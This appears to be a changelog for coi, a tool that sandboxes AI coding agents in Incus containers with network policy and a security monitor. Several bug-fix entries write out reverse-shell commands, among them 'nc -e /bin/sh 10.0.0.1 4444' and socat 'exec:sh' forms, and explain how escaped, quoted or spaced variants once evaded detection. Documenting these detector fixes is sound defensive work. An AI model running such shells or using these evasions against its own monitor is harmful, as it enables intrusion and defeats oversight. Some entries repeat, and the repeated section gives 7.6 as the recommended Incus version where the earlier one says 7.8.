- [Breaking] **A fresh `coi shell` refuses to launch when an Incus profile defeats the kernel-surface hardening** — with `[security] reduce_kernel_surface = true` (or `[container] docker = false`), an attached Incus profile pinning a key the hardening needs unset (e.g. `security.nesting=true`) used to be ignored by a fresh `coi shell`: the container booted with the wider surface. `coi run` and `coi container launch` already refused it. Now a fresh `coi shell` stops before the container's first boot with `kernel-surface policy cannot be enforced: <key>=<value> remain(s) in effect via an attached Incus profile ...`, naming the key, and removes the container it created (a delete-protected one is kept stopped). To launch again: remove the key from the container's Incus profile (`incus profile unset <profile> <key>`), or relax `[container] docker` / `[security] reduce_kernel_surface`.
- [Breaking] **`coi build` runs the build container under your `[network]` policy** — the image build container used to get an open network path whatever your config said. It now runs under the `[network]` section that applies to the build — `coi build`, `coi build --profile X`, `coi build --all` and the auto-build `coi shell` and `coi run` offer for a missing image: `restricted`, `open` and `learn` build under their own settings; `allowlist` and `none` build in restricted mode with the private-network and metadata blocks forced on and `allowed_domains`, `dns_servers`, `allow_local_network_access` and `allow_host_access` dropped, so package downloads still work; a non-empty `allowed_ports` gains 80 and 443 (`none` ignores `allowed_ports`, so a build under it has no port cap). A build whose policy the host cannot enforce now stops before the container is created: every mode needs usable nft except `open` or `learn` with `block_metadata_endpoint = false`; Ctrl-C during a build stops it and removes the container and its rules. A build script that reaches a private network, a metadata endpoint or a port your `allowed_ports` caps now fails.
- [Breaking] **`coi container start` resumes a frozen container only under its network policy** — a frozen coi container could hold no nft rules, and start resumed it before any rule was in place. Now start follows the `coi unfreeze` rule: an intact policy is left exactly as it is and the container simply resumes; a torn-down one is rebuilt around the resume — egress blocked while frozen, resume, apply the policy the container's session saved; with no saved policy the container resumes only when a complete policy is verifiably in place. A container whose policy cannot be verified or enforced is never started: it stays frozen and coi exits with an error naming the cause and the way out. A coi container whose status Incus cannot report is now refused in every mode: it may be frozen, and nothing about it can be verified; before, only a restricted, allowlist or none caller refused it, an `open` or `learn` one started it unchecked. Before, an `open` or `learn` start resumed the container whatever rules it had; a restricted, allowlist or none one already refused only a container whose eth0 had no NIC anti-spoofing keys.
- [Breaking] **A `secret_paths` file that the host replaces during a session is masked again** — a mask covers the file that was there when the container started. A new file at that path (a rename onto it, or a delete and create) now gets the mask too, without a restart or an interruption, also after a detach and after `coi container start`. The container may read the new content until the mask is set. The tmux status line, the session log (`coi run`: stderr), `coi audit` (`evidence.policy.point` `secret_mask`) and a `Secrets:` line in `coi list` (`secrets_rehidden_at` in `--json`) report it. If the mask cannot be set again, coi freezes the container with `Reason: secret_paths`; if the container is stopping, coi forces that stop after 5 s instead. `coi unfreeze` and `coi container start` resume a frozen container only after they have set its masks; `coi shell` and `coi run` refuse one that has masks and name `coi unfreeze`, and a graceful `coi container stop` of it is forced. A write into the existing file keeps the mask. A session with masked files now runs a supervisor process, also with monitoring off.
- [Breaking] **`coi container start` now enforces the kernel-surface hardening on a stopped container** — with `[security] reduce_kernel_surface = true`, `[container] docker = false` or `[security] passwordless_sudo = false`, `coi container start` used to boot a stopped container whatever kernel-surface config it carried, ignoring an attached Incus profile that pinned a key the hardening needs unset (e.g. `security.nesting=true`). `coi run` and `coi container launch` already enforced it. Now a stopped coi container is converged to the policy before it boots (its own keys rewritten to match, as `coi shell` and `coi run` do, with their reconcile notice); a key an attached profile supplies, which no per-container write can override, is refused — naming the key — and the container is left stopped and exactly as found: a convergence that ends in a refusal writes its changes back. A container outside coi's naming scheme is never written to and refused only for a profile-supplied key; one whose state Incus cannot report, or that `incus list` does not find locally, is refused rather than booted unchecked, keeping a plain start's exit codes (3 when Incus is unreachable, 4 when there is no such container). To start a refused container: remove the key from its Incus profile (`incus profile unset <profile> <key>`), or relax the setting.

### Changed

- [Change] **Minimum Go version is now 1.27** — building from source now needs Go 1.27+.
- [Change] **Incus 7.8 is recommended, and coi warns on older Incus** — the recommended version moves from 7.6 to 7.8: hosts on 7.6 or 7.7 now get the startup warning of `coi shell`, `coi run` and `coi build`, the `coi health` recommendation note and the `install.sh` note, as hosts below 7.6 did before. The warning also says that current Zabbly lts-7.0 packages carry backported security fixes.
- [Change] **coi accepts Incus 6.0 servers** — the minimum required Incus server version is 6.0, not 6.1: the startup version check of `coi shell`, `coi run` and `coi build` now accepts the Incus packages Ubuntu 24.04 (6.0.0), Ubuntu 26.04 (6.0.5) and Debian 13 (6.0.4) ship instead of refusing them. 6.0.0 has known Incus bugs, fixed in later releases, that can break nested Docker and system services in the container. 7.8 stays the recommended version, so those hosts still get the startup warning to upgrade. `install.sh` still offers the Zabbly upgrade below 6.1.
- [Change] **`coi monitor` lists the threats the session monitor logged** — text output now shows, under the live rows, up to 10 threats the session's monitoring daemon logged for the container in the last 24 hours, newest first: time with date, level, title, category, description and, for a sensitive-file threat, the file and the process fields the record carries. A threat both live and logged is one row showing the action the daemon took. JSON output is unchanged; `coi audit` prints the whole audit log. Threat fields and process command lines are printed on one line, shortened.
- [Change] **Where to find OpenCode v1 sessions that `opencode2` took over on 0.16** — if you ran `opencode2` on coi 0.16 in a workspace that already had OpenCode v1 sessions from coi 0.15 or older, `opencode` may start without them: they are in `~/.coi/tool-data/opencode2/<hash>/share`. To get them back, stop every container on that workspace (`coi container stop <name>`) — a session that ended with `exit` can leave its container running, and a running container keeps the old directory mounted — then copy the whole directory to `~/.coi/tool-data/opencode/<hash>/share` (same `<hash>`). If the target already exists, move it aside first: it may hold newer `opencode` sessions, and the two directories can't be merged.
- [Change] **`coi clean` removes lock files of containers that no longer exist** — `~/.coi/locks` keeps one launch lock per workspace identity and one cleanup lock per slot-named container ever cleaned up, so a host that creates a new container per session grows one file per session forever. The default clean step now removes the locks whose container is gone from every Incus project; a lock held by a launch or cleanup in progress is kept, and `--dry-run` only counts.
- [Change] **Slot lookup asks Incus only for this identity's instances** — finding a free or reusable slot listed every instance on the host and kept this workspace's names in Go; the `incus list` call now carries a name filter, so containers of other workspaces no longer slow it down.
- [Change] **Faster container start** — `coi run` checks Incus availability and version side by side, and in restricted and allowlist network modes `coi shell` and `coi run` create a new container with its eth0 anti-spoofing keys and IPv6 settings in the same Incus call.
- [Change] **The auto-build prompt names the file its build steps come from** — when `coi shell` or `coi run` finds a custom image missing, the prompt now says `Image 'X' not found. Its build steps come from "/path/to/config.toml".` before asking whether to build, so you can see which file's `[container.build]` script or commands would run. The coi-default image is built from the script embedded in coi, so its prompt is unchanged.

### Bug Fixes

- [Bug Fix] **A `python -c` that reaches only this machine no longer kills the container** — a Python one-liner that names a socket and shows only literal loopback addresses (`localhost`, 127.0.0.0/8 or `::1`), such as a port probe of a dev server, is now reported as HIGH: with `auto_pause_on_high` (the default) the container is paused and `coi unfreeze` resumes it, instead of being killed. The addresses are read from the places a one-liner shows them: a socket tuple, the value of `host=` or `address=`, the host a call takes directly (`HTTPConnection`, `getaddrinfo`, …), a URL with or without a port, a `host:port` endpoint — and through the quoting a wrapper puts around the command, so a probe run inside `bash -c` counts the same as one run directly. A command line that shows an address that is not loopback in one of those forms — a remote host name or IP, a wildcard bind (`0.0.0.0`, `::`, an empty host) — stays CRITICAL, and so does one that shows no address at all. Other patterns and the `reverse_shell_one_liners` setting are unchanged.
- [Bug Fix] **`coi snapshot --help` claimed snapshots capture all files and session data** — the text said snapshots capture the complete container state including all files and session data. The workspace and other host-mounted directories (extra mounts, some tools' session storage) are not part of the container's disk: a snapshot does not capture them and a restore does not roll them back. The help text now says so; snapshot and restore behaviour is unchanged.
- [Bug Fix] **The security monitor no longer flags loopback-only socat use as a reverse shell** — a `socat` command with common options whose network addresses are all literal loopback addresses (`localhost`, 127.0.0.0/8 or `::1`), such as a port probe, a database client or a port forward, no longer kills the container. Everything the check does not recognize stays CRITICAL as before: a non-loopback, variable or unreadable address, a listener without a loopback `bind=`, an option or address form off the list, a shell command line that uses a variable, a substitution or a shell network redirection, and any `EXEC:`, `SYSTEM:` or `SHELL:` address. A shell command split over lines with a backslash-newline is now read as one command, as a shell reads it, for every reverse-shell pattern.
- [Bug Fix] **coi finds `nft`, `iptables` and `ufw` when `/usr/sbin` is not on the user's PATH** (#1370) — on Debian a regular user's PATH has no `/usr/sbin` or `/sbin`, so coi concluded nft was not installed although `sudo nft` worked: `coi shell` in restricted or allowlist mode stopped with `nft not installed, boot block skipped`, and `coi health` reported nft as not installed. coi now also looks in `/usr/local/sbin`, `/usr/sbin` and `/sbin`, and runs the binary it found for `nft --version` and `iptables -V`. Adding the sbin directories to PATH is no longer needed.
- [Bug Fix] **`coi shell --resume` with `[tool] memory = "fresh"` no longer deletes a later crashed session's unsaved memory** — when the fresh resume of s1 cleared tool memory that a later session s2 of the same tool had left in the container, and s2 had crashed before saving the turns it wrote since its last save, the clear erased the only copy of those turns. The resume now saves that memory into s2 first: into s2's own session when its metadata names this container, under a new session id when it names another container or cannot be read, and not at all when the container's memory is no newer than s2's saved copy. When that save cannot finish, the resume refuses with an error naming s2 and leaves the container and its memory untouched: retry, resume s2 (which keeps the memory in place), or resume s1 with `--slot <free slot>` to use a new container. A session that starts twice without ever saving now carries its first start as the memory match time, so turns written before the second start stay newer than a later partial save.
- [Bug Fix] **The log watcher reads at most 1 MiB of each log per poll, only from regular files** — the auth-log watcher now tails each watched log (the auth log, syslog and the audit log) from its newest part, at most 1 MiB per poll, and only from a regular file: a FIFO or a directory at a log path is skipped, and a symlinked log is read at its target when the target is a regular file, on the host path and inside the container alike. When a read is cut, a log is skipped, or the tail stops answering a log, the session log says so once per log, naming the skipped bytes where there are any. The fallback read through Incus now tails the new part inside the container — all logs that need it in one call — instead of copying the whole log to a host temp file.
- [Bug Fix] **the incus-admin group hints name `newgrp incus-admin` first** — after adding you to `incus-admin`, the installer's closing message said "Open a new shell (or log out and back in)", two other installer hints named only logging out and back in, and one installer hint plus the `coi health` and launch-error messages named `newgrp incus-admin` second. A new shell in the same login session keeps the old groups, and in a hand-made Lima or Colima VM a new login does not help either, because the SSH connection is reused. Every hint now names `newgrp incus-admin` first — it works in those VMs too — and logging out and back in second, which is also the way out where `newgrp` is not installed (Ubuntu 26.04 moved it to `util-linux-extra`, which the desktop image does not include).
- [Bug Fix] **`scripts/install-nft-deps.sh` names `newgrp systemd-journal` first** — the helper, which the `coi health` nft hints send you to, said to log out and log back in (or run `newgrp systemd-journal`) to activate the group; a new login does not activate it in a hand-made Lima or Colima VM, because the SSH connection is reused. It now names `newgrp systemd-journal` first and logging out and back in second.
- [Bug Fix] **the launch-error daemon hint enables the Incus unit** — when the daemon did not answer and your `incus-admin` group was already active, coi printed `sudo systemctl start incus`; a unit that was only started is down again after the next reboot. The hint now prints the installer's command: `sudo systemctl enable --now incus`.
- [Bug Fix] **A watched sensitive file or log behind a symlink in the container is now watched at the target the container sees** — the sensitive-file and log watchers now resolve each watched path inside the container root, so a symlinked path (for example `/root/.ssh` pointing at another directory) watches the file the container uses. A sensitive file on a different filesystem inside the container (for example a volume) is no longer watched; logs keep being watched and read as before. The resolution needs `openat2` (Linux 5.6); without it the sensitive-file watcher reports monitoring as disabled.
- [Bug Fix] **`coi health --help` listed only three exit codes** — the text gave `1` as degraded only and omitted `5`. `1` also covers errors that stop the command before any check runs (unknown `--profile`, `--dry-run` without `--fix`), `2` also covers usage errors (unknown flag, extra argument, invalid `--format` value), and `5` is returned when the config and the `--profile` are each valid but invalid when merged. The exit codes themselves are unchanged.
- [Bug Fix] **`coi image info` and `coi container info` print JSON with `--format json` / `--json`** — before, both passed `--format=json` to the incus client, which has no such flag on `incus image info` and `incus info`, so every JSON request failed with `unknown flag: --format` and exit 1. Now the JSON comes from the Incus API: the image's record (fingerprint, size, architecture, aliases, properties) or the container's record (config, devices, expanded devices, state). Text output is unchanged, and an unknown name ends with the same error and exit code as text mode.
- [Bug Fix] **The two-`.aws`-locations warning names the path coi checks** — the recommendation named the macOS path (`/Users/<name>/.aws`) and told the user to sign in there, but the check reads only the VM's `~/.aws`: a user who followed it left the VM's `~/.aws` without a working sign-in (or removed it as the out-of-sync copy) and the session failed the check anyway. The warning now names the VM path and says to run `aws sso login` inside the VM.
- [Bug Fix] **`coi image publish` no longer loses a running ephemeral container** — the publish stops a running container first, and Incus deletes an ephemeral one (`coi run` without persistent, `coi container launch --ephemeral`) on that stop: the command failed with `Instance not found`, and the container was gone without an image. The container is now kept through the stop, published, and then deleted as any other published container; a `coi run` still using it ends without deleting it first. If the publish fails, the container stays, no longer ephemeral and marked persistent, and the error names it. A container that is running again when the publish is done (a new session reused it) is no longer deleted under that session. When only the delete fails, the error now says that the image was published and the container was not deleted, instead of `failed to publish container`.
- [Bug Fix] **NFT network monitoring reads the first kernel log event even when the journal had none at start** — on a host whose systemd journal held no kernel entry when the session started (a fresh VM, after a journal rotation or vacuum), the monitor read no kernel log event for the whole session; it now starts from the journal head in that case. With kernel entries already present, only events logged after monitoring starts are read, as before.
- [Bug Fix] **Claude's conversation is found when the workspace is mounted at its host path** — with `[paths] preserve_workspace_path = true` or a linked git worktree, the workspace has its host path inside the container and Claude stores the conversation under that path, but `restart_on_max_duration`, `--resume` and `coi tool spec --continue` looked only in the `-workspace` project directory and did not find it: the restart and `coi tool spec --continue` started a new session, and `coi shell --resume` opened Claude's session picker instead of resuming the conversation. Discovery now looks in the project directory of the path the workspace is actually mounted at. A save whose conversation sits under another project directory (the setting changed between runs) is still not resumed — coi looks only in the directory of the current workspace path — so there the restart and `coi tool spec --continue` start a new session and `coi shell --resume` opens an empty picker.
- [Bug Fix] **macOS: the Keychain login hint names `coi shell --resume` for a reused persistent container** — the hint said to export the login on the Mac and start coi again, but a plain `coi shell` that reuses a persistent container copies no host config or credential files once the container has any of the tool's, so the exported login only reached the container through `coi shell --resume`, which needs a saved session; the hint now names that command and its saved-session condition.
- [Bug Fix] **The error for a metadata block that cannot be enforced says coi refuses to continue** — when open mode cannot install the cloud metadata reject (`block_metadata_endpoint`, the default), the error claimed `coi does not start the container`, but a launch (`coi shell`, `coi run`, `coi container start`, `coi container launch`) starts the container and then stops or deletes it; the text now says `coi refuses to continue without it`, true for a launch and for `coi unfreeze`, which leaves the container frozen.
- [Bug Fix] **`coi run --prompt` removes the prompt file it staged in the container** — each fire wrote `~/.coi/runs/<session-id>.prompt` and left it there; a persistent container (`[container] persistent = true`) kept one file per fire. The file is now deleted once the agent exits, whatever its exit code; the prompt is opened before the agent starts, so even an agent that exits without reading it leaves no reader the delete could race, and no false error appears. The agent's exit code and output are unchanged. A run ended by Ctrl+C, a `max_duration` stop or a failed launch can leave the file behind.
- [Bug Fix] **Switching a persistent container's tool to codex clears the previous tool's container env** — after a session of a tool that sets container env (claude with a profile-set model or effort, or goose, pi or omp, which always set theirs), switching that container's tool to codex left those `environment.*` keys in place, so every later exec in the container (a manual `claude`, `coi container exec`) still saw the old tool's settings. A codex launch now unsets the keys the earlier launch recorded, as a switch to any other tool already did.
- [Bug Fix] **A file access from the host no longer raises a sensitive-file threat** — `incus file pull` or `coi file pull` of a watched file such as `/etc/shadow`, or a push onto a watched path, opens or writes it from outside the container's cgroup, and the security monitor flagged it as a container threat — a HIGH credential read or a HIGH or CRITICAL persistence write — which `auto_pause_on_high` / `auto_kill_on_critical` could act on. The watcher now drops events whose opener is positively on the host; accesses inside the container are flagged as before.
- [Bug Fix] **`coi shell --resume` keeps the container's memory when the saved copy holds none or is older** — with `[tool] memory = "fresh"`, resuming a session whose saved copy held none of the tool's memory (killed or rebooted before the first save) removed the tool's memory without putting anything back, losing the only copy of the conversation. The same loss hit a session saved, resumed and then lost before saving again: the older saved copy replaced the newer memory. A saved copy that holds no memory or cannot be read keeps the container's memory with a warning, as before. Each launch that clears memory, restores a saved copy over it, or creates the container stamps a per-tool mark with the session's id; a fresh resume keeps memory only when that mark names it and some memory file is newer than when the container's memory last matched the saved copy (metadata's `memory_matched_at`, stamped by a full save or a restore; a save whose pull stopped early does not move it). A launch that touches no memory - a run, another tool, an attach - leaves the mark and the memory's owner alone. Without a mark (a pre-mark container), newer memory is kept with the could-not-compare warning only when the saved metadata names this container and no newer saved session of the tool names it, and restored otherwise; an unreadable age keeps too: a failed check never removes memory.
- [Bug Fix] **`coi run` shows the warning for an allowlisted name that resolves to the host** — an `allowed_domains` name that resolves to an address of the coi host stays closed unless another entry opens that address (allowlist mode opens the host only for literal entries), and the warning about it went only to the `coi shell` session log file; `coi run`, `coi container start` and `coi container launch` dropped it. All four now print it when they apply network isolation, once per address, and only when no entry opens the address; `coi shell` keeps it in the session log too. Nothing is printed with `allow_host_access` on.
- [Bug Fix] **`coi audit --file` and the dump stop on Ctrl+C and SIGTERM while printing** — with a reader that stopped consuming (a paused `| less`), the commands sat in the blocked write and ignored both signals. A signal now ends the print within half a second, with exit 0 while the reader is still there (SIGPIPE, exit 141, is possible only when Ctrl+C also ends the reader; `less` stays open and `coi` exits 0). The record being written arrives whole if the reader takes it within that time; else it is cut.
- [Bug Fix] **The reverse-shell monitor now alerts on a socat address with an escaped keyword or a reverse shell under a spaced path** — real socat strips backslash escapes in an address and the collector records a program path as one word, but the monitor read the address keyword bare and split a spaced path into a program and an argument. Such forms now alert like the bare ones, each word read on its own; a keyword that still spells no socat address keyword once unescaped gives no alert.
- [Bug Fix] **`coi audit` stops on Ctrl+C and SIGTERM while printing** — with a reader that stopped consuming (a paused `| less`), the dump, `--file` and `--follow` sat in the blocked write and ignored both signals. A signal now ends the print within half a second, with exit 0 while the reader is still there (SIGPIPE, exit 141, is possible only when Ctrl+C also ends the reader; `less` stays open and `coi` exits 0). The record being written arrives whole if the reader takes it within that time; else it is cut.
- [Bug Fix] **The reverse-shell monitor now alerts on a socat address with an escaped keyword or a reverse shell under a spaced path** — real socat strips backslash escapes in an address and the collector records a program path as one word, but the monitor read the address keyword bare and split a spaced path into a program and an argument, so `t\cp:host:port exec:sh`, `tcp:host:port e\xec:sh`, or a reverse shell under a path carrying a space (`/tmp/my dir/nc -e /bin/sh 10.0.0.1 4444`, `/tmp/my socat tcp:host:port exec:sh`), gave no alert. Such forms now alert like the bare ones, each word read on its own; a keyword that still spells no socat address keyword once unescaped, such as `t\cpSocket:`, gives no alert.
- [Bug Fix] **`coi shell <alias>` run from inside the alias's own project no longer loads the project config twice** — the alias workspace's `.coi/config.toml` was overlaid whatever the cwd was, so launching from that same project merged the file a second time over the copy `config.Load` had already read from the cwd: list settings were added twice, and a single `[[mounts.default]]` entry then failed the launch with `nested mount paths detected: '/data' and '/data' conflict`. The overlay now runs only when the alias workspace is a different directory than the cwd, as it already did for `-w`; a symlinked spelling of the project counts as the same directory.
- [Bug Fix] **`coi shell <alias> -w <dir>` no longer warns that `-w` is ignored when `-w` names the alias's workspace through a symlink** — the two paths were compared as strings, so a symlinked spelling of the same directory printed `Warning: alias '<alias>' uses workspace <A>; ignoring -w <B>` although the launch was unchanged. The comparison now follows symlinks; a `-w` naming another directory still warns.
- [Bug Fix] **`coi shell -w <dir>` and `coi run -w <dir>` launch from a deleted working directory** — started from a directory that no longer exists (a removed worktree), `coi run -w` failed with `failed to get working directory` and `coi shell -w` started but silently skipped the workspace's project config. An unreadable cwd now simply matches no workspace: both launches proceed and apply the `-w` workspace's `.coi/config.toml` once.
- [Bug Fix] **Audit event timestamps no longer go backwards within one second** — the in-container audit collector stamped events with `date +%FT%T.%3NZ`; uutils date 0.10.0 (Ubuntu 26.04) drops the ms field's leading zeros before cutting it to width, so `.018952348` printed `.189` and two events in the same second could sort backwards (`.882` then `.101`). The ms field is now cut from `%N`, which is zero-padded on GNU and uutils alike; a date without `%N` (busybox) gets no ms field.
- [Bug Fix] **A symlinked cwd with `-w` naming the directory it points at no longer loads the project config twice** — coi compared the cwd and the `-w` path as strings, so when the cwd was a symlink to the project and `-w` named the real directory, they looked like two directories and the same `.coi/config.toml` merged a second time over the copy already read from the cwd: list settings were added twice (a `[[mounts.default]]` entry was duplicated). The comparison now follows symlinks, so the project config loads once, and a `coi trust` approval recorded under either spelling of the project path counts for the other; a repo that symlinks its `.coi` (or its config file) into another project does not inherit that project's approval.
- [Bug Fix] **`coi clean` no longer deletes a container that a session took back while it was asking** — `coi clean` listed the stopped containers, asked `Delete these containers? [y/N]`, then force-deleted each one by name. A `coi shell` or `coi run` that restarted or recreated one of them while the question was open lost its running container. Before each delete, `coi clean` now takes the container's launch and cleanup locks and asks Incus again. It skips a container, and says why, when a coi launch or session cleanup holds a lock (launches and session cleanups take these locks for slot-named containers only: a `coi shell --container <name>` cleanup holds one only when `<name>` is a slot name), when the container is gone or no longer stopped, or when its instance UUID differs from the one it listed (the container was recreated).
- [Bug Fix] **coi shows the warning for a host address that an entry leaves closed** — in restricted and allowlist mode, a `[[network.hosts]]` or `allowed_domains` entry that names an address of the coi host opens it only on its ports (else `allowed_ports`); without any, the address stays closed. The warning about it was dropped by `coi run`, `coi container start` and `coi container launch`, and went only to the session log file in `coi shell`. All four now print it once per entry when they apply network isolation. It names the entry and how to open the address: ports on the entry, `allowed_ports` for an entry without ports, or `allow_host_access = true`. In allowlist mode an `allowed_domains` entry with only ports 53 and 853 opens nothing either, and the warning says so. Nothing is printed with `allow_host_access` on — not on screen, in the `coi shell` session log, or from `coi hosts add`.
- [Bug Fix] **The auto-build error for a custom image with no profile names a working remedy** — answering `y` at `Build it now?` for a custom image declared in the top-level or project config without a `[container.build]` section failed with `cannot auto-build ... then run 'coi build --profile <profile>'`, but no profile authors that image, so no `--profile` value builds it. The error now says to add a build script or commands to the config that sets the image and run `coi build` in that project's directory, because `coi build` reads the config of the directory it runs in. The same wrong remedy was in the `image ... not found` error and in the stale-base warning and error: with no profile in use they now name a bare `coi build` to run in the project directory whose config sets the image (that config's `[container.build]` builds it), the stale-base one adds `--force` because the image exists and a plain build skips it, and with a profile they name the profile itself instead of the `<profile>` placeholder.
- [Bug Fix] **The security monitor no longer flags a connection to the container's own address** — outside open mode, opening a local service or a published Docker port through the address `hostname -I` prints was reported as a private address and paused the container. A port on the suspicious-port list, such as 8080, is still flagged.
- [Bug Fix] **A missed I/O sample no longer inflates the next one** — when the monitor could not read a container's cgroup `io.stat` for one poll, it counted that poll as zero I/O and reset its baseline, so the next readable sample reported every byte since the container started as one interval: a false HIGH "Large container I/O read detected" that could pause the container. A failed read is now a missed sample: the poll reports a filesystem error once, when the failures start, its /tmp disk-space check keeps running, and the next readable sample counts only the I/O since the last good one and is judged per poll interval.
- [Bug Fix] **The reverse-shell monitor now alerts on a socat address with quoted keyword, host or port parts** — real socat strips a matched quote pair anywhere in the keyword, the host or the port, but the monitor required a bare keyword, host and port. Such addresses now alert like the bare ones, each word read on its own so a quote in another word does not hide the address; a mismatched quote pair gives no alert.
- [Bug Fix] **The launch auto-build applies `[container.build] compression` to `coi-default`** — answering `y` at `Build it now?` built `coi-default` ignoring the configured `compression`, while `coi build` applied it; the auto-build now builds with the configured compression, as `coi build` does.
- [Bug Fix] **`coi unfreeze <name>` matches the name literally** — the name reached Incus as an unquoted regex: `coi unfreeze c1` reported `c10`'s status when no `c1` existed and the unfreeze then failed on the queried name (a name with a regex metacharacter matched another container too, and the filter is case-insensitive, so `c1` matched `C1`). Now only a container with exactly that name is found; the supervisor's stop check and the ephemeral start retry match names exactly too, so a case-variant container no longer hides a deletion.
- [Bug Fix] **The incus-admin re-exec keeps environment values off sudo's command line and forwards signals to the command** — the re-exec forwarded the caller's environment as `env NAME=value` arguments to sudo; the values now reach the re-executed coi through a temporary file only the user can read, deleted before coi continues or exits — also when the sudo call fails after its passwordless check — and the re-executed coi starts with the same environment the original invocation had. While it waits for sudo, coi also forwards SIGINT, SIGTERM, SIGHUP and SIGQUIT sent to its own pid on to the command — including a SIGINT to a coi a script started in the background, where the shell hands background jobs an ignored SIGINT: the waiter catches it and passes it on, so `kill -INT <coi pid>` reaches the command there too — a command that handles SIGINT stops and one that ignores it does not, exactly as when the group is active and no re-exec happens.
- [Bug Fix] **`--resume` with claude ignores conversation files whose name is not a UUID** — before, coi chose the newest `.jsonl` file whatever its name, and the resume could fail when the name was not a conversation ID. Only `<uuid>.jsonl` files count now; when none is left, coi starts `claude --resume` without an ID, as when it finds no conversation.
- [Bug Fix] **`coi audit --follow` no longer misses a process that starts as the stream opens** — the in-container collector captured its first process snapshot concurrently with announcing `collector.started`, so a process that started while that capture was still running landed inside the baseline and was never reported as a new `exec` event for as long as it lived. The baseline is now captured before `collector.started` is emitted, so a process that starts after the host sees the stream open and is still running when the next snapshot is taken is always reported.
- [Bug Fix] **The I/O rate no longer counts the disk-space check in its interval** — the read and write rates divided the bytes between two `io.stat` reads by the time between two whole polls, so a slow disk-space check on the previous poll shrank the next interval and inflated the rate (a benign 6 MB/s read could report 31 MB/s and auto-pause the container). The interval now spans the `io.stat` reads themselves.
- [Bug Fix] **Closing or powering off a session no longer reports "Container kept running" while the container is still stopping** — after `close` or `sudo poweroff` in the container, Incus can briefly list it as stopped or failed and then as running again; coi acted on that transient answer: it printed "Container kept running" and left an ephemeral container behind, or said a persistent container was kept (stopped) while Incus still listed it running. coi now waits until the container has verifiably stopped before deciding, and when the stop never confirms it treats the container as running instead: an ephemeral container is no longer force-deleted and a persistent one is no longer reported as kept (stopped) while it is actually alive. When Incus keeps answering only a transient state (Stopping, Error), coi now warns and leaves the container untouched rather than force-stopping or deleting it.
- [Bug Fix] **`coi container exists` matches the name literally** — the query reached Incus as a regex: `coi container exists 'coi-a.b'` answered yes when only `coi-aXb` existed, and `c1` answered yes when only `C1` existed (the filter is case-insensitive). Now only a container with exactly that name answers yes.
- [Bug Fix] **The resume command `coi info` printed did not resume the session it showed** — it printed `coi shell --resume <session-id>` with a space; `--resume` takes a session ID only with `=`, so the printed command treated the ID as a workspace alias and failed with `alias "<id>" not found` unless the ID happened to match a registered alias. It now prints `coi shell --resume=<session-id>`.
- [Bug Fix] **`coi info --profile <name>` prints the profile in the resume command** — the printed command left out the profile, and without it `coi shell` does not find a session of a tool that only the profile selects. The command now ends with `--profile <name>`.
- [Bug Fix] **`coi clean` keeps the audit log of a container whose session supervisor still runs** — a session started by coi 0.19.0 keeps its monitors running without locking the audit log, and its nft monitor writes only when it sees a threat: after a week without one, `coi clean` pruned the live log and the next threat event was lost. `coi clean` now also skips a log whose container's session supervisor lock (`~/.coi/run/<c>.supervisor.lock`) is held, which covers such a session even when the container is outside the current `[incus] project` or prefix.
- [Bug Fix] **The installer and the CI/Lima setup check Zabbly's signing key before apt trusts it** — `install.sh`, `scripts/lima-guest-setup.sh` and the `setup-incus` action downloaded `https://pkgs.zabbly.com/key.asc` and made apt trust it without comparing it with a fingerprint. The key is now downloaded to a temporary file and installed only when it is exactly one key with Zabbly's published fingerprint (`4EFC590696CB15B87C73A3AD82CC8797C838DCFD`); what apt gets is gpg's own export of that key, not the downloaded bytes. A refused key stops the run in all three places with both fingerprints in the message and nothing written under `/etc/apt`; `install.sh` then stops the whole installer instead of asking whether to continue without Incus, and `install.sh` installs `gnupg` when `gpg` is missing (the Lima guest installs it with its other packages). `install.sh` also checks, after `apt-get update` and before installing, that apt's `incus` candidate comes from `pkgs.zabbly.com`, and otherwise reports a failed Incus install instead of silently installing Ubuntu's 6.0, below coi's 6.1 minimum. The CI/Lima setup still uses Ubuntu's package when Zabbly is unreachable, but never after a refused key.
- [Bug Fix] **The security monitor flags a shell whose stdin or stdout is a TCP socket of another network namespace** — before, only sockets of the shell's own namespace counted; now a socket of another network namespace counts too. In an image without python3 (`images:debian/*`) the check needs coi to run as root: it then reads the shell's file descriptors from the host.
- [Bug Fix] **Restricted mode fails when it cannot find the gateway** — setup logged "Could not auto-detect gateway IP" and built the rules without it; it now stops with the detection error, the boot block left in place, as allowlist mode already did. The `coi health` network check fails too when it cannot read the gateway.
- [Bug Fix] **A large context file no longer makes a reused container report a skipped check** — setup steps over 96 KiB in total (e.g. with a big `[tool] context_file`) were sent to the container one by one, and their outputs ran together: when the timezone also changed, the `coi shell` grants report said `(could not check the container for files copied by earlier sessions)` although the check had finished. The steps now always run as one script sent on stdin, with no size limit, and every file is written to a temp file and renamed into place.
- [Bug Fix] **The reverse-shell monitor reads only the -c argument of a shell as code** — a shell's positional arguments after its code (`sh -c 'echo' 'x; nc -e ...'`) were read as code and flagged as a reverse shell; the monitor now reads the process's argv words.
- [Bug Fix] **A failed or interrupted persistent `coi shell` launch removes the container it created** — before, a container that a persistent launch had just created was stopped and kept, and kept holding its bridge address; now it is deleted like a non-persistent one. A delete-protected container, or an existing container the launch restarted, is still stopped and kept.
- [Bug Fix] **A failed immutable-lock manifest save no longer leaves protected paths immutable** — coi set the host-side immutable attribute and then saved the manifest that `coi clean` and session cleanup use to clear it; when the save failed, the paths stayed immutable until `sudo chattr -R -i`. coi now saves the manifest first and sets no attribute when it cannot.
- [Bug Fix] **`coi container launch` removes the container it created when a launch check refuses** — a `coi container launch` that created a container and then had a start-time check refuse it (the kernel-surface check, with `[security] reduce_kernel_surface = true`, `[container] docker = false` or `[security] passwordless_sudo = false` and an attached Incus profile pinning a key the hardening needs unset, or the privileged-container check when `security.privileged=true` is set) used to leave that created, never-started container behind; `coi run` already removed it. The launch now deletes a container it created itself; a name Incus already had, or one another process created in the meantime, is left alone.

### Changed

- [Change] **coi accepts Incus 6.0 servers** — the minimum required Incus server version is 6.0, not 6.1: the startup version check of `coi shell`, `coi run` and `coi build` now accepts the Incus packages Ubuntu 24.04 (6.0.0), Ubuntu 26.04 (6.0.5) and Debian 13 (6.0.4) ship instead of refusing them. 6.0.0 has known Incus bugs, fixed in later releases, that can break nested Docker and system services in the container. 7.6 stays the recommended version, so those hosts still get the startup warning to upgrade. `install.sh` still offers the Zabbly upgrade below 6.1.
